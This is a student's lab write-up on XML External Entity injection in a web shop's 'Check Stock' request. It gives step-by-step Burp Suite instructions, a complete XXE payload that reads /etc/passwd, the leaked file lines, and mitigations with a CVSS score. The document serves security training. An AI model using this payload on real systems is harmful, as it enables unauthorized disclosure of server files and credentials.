# Exploiting XXE Using External Entities to Retrieve Files

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application is vulnerable to XML External Entity (XXE) Injection in the "Check Stock" functionality. The application processes user-supplied XML input without properly disabling external entity resolution.

An attacker can define a malicious external entity within the XML document and instruct the XML parser to retrieve local files from the server's filesystem. In this lab, the vulnerability is exploited to read the contents of the `/etc/passwd` file from the underlying operating system.

The retrieved file contents are reflected in the application's response, resulting in unauthorized disclosure of sensitive server information.

---

## Steps to Exploit

1. Navigate to any product page.
2. Click the **Check Stock** button.
3. Intercept the resulting POST request using Burp Suite.
4. Locate the XML request body.
5. Insert the following DOCTYPE declaration between the XML declaration and the `stockCheck` element:

```xml
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
```

6. Replace the value of the `productId` element with a reference to the external entity:

```xml
&xxe;
```

7. Forward the modified request.
8. Observe that the response contains the contents of the `/etc/passwd` file.

---

## Proof of Concept
![alt text](image.png)

### Malicious XML Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

### Server Response

```text
Invalid product ID:
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

### Result

The application retrieves and returns the contents of the server's `/etc/passwd` file, confirming successful XXE exploitation.

---

## Impact

- Unauthorized disclosure of sensitive files from the server.
- Exposure of operating system information.
- Leakage of application configuration files and credentials.
- Potential access to internal network resources.
- May facilitate Server-Side Request Forgery (SSRF) attacks.
- Increased risk of further system compromise through information disclosure.

---

## Mitigation / Remediation

1. Disable DTD processing in XML parsers.
2. Disable external entity resolution.
3. Use secure XML parser configurations by default.
4. Implement strict input validation for XML data.
5. Use less complex data formats such as JSON when possible.
6. Restrict application access to sensitive filesystem locations.
7. Keep XML parsing libraries updated with security patches.
8. Conduct regular security assessments and code reviews.

---

## CVSS Score

**CVSS v3.1 Score: 7.5 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple XML payload required)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No user interaction required)

**Scope:** Unchanged (Impact remains within the vulnerable application)

**Confidentiality Impact:** High (Sensitive server files can be disclosed)

**Integrity Impact:** None (No modification of data observed)

**Availability Impact:** None (No service disruption observed)

---

## Conclusion

The application is vulnerable to XML External Entity (XXE) Injection due to insecure XML parsing. By defining an external entity that references a local file, an attacker can retrieve sensitive information from the server. This vulnerability poses a significant confidentiality risk and should be remediated by disabling external entity processing and adopting secure XML parsing practices.
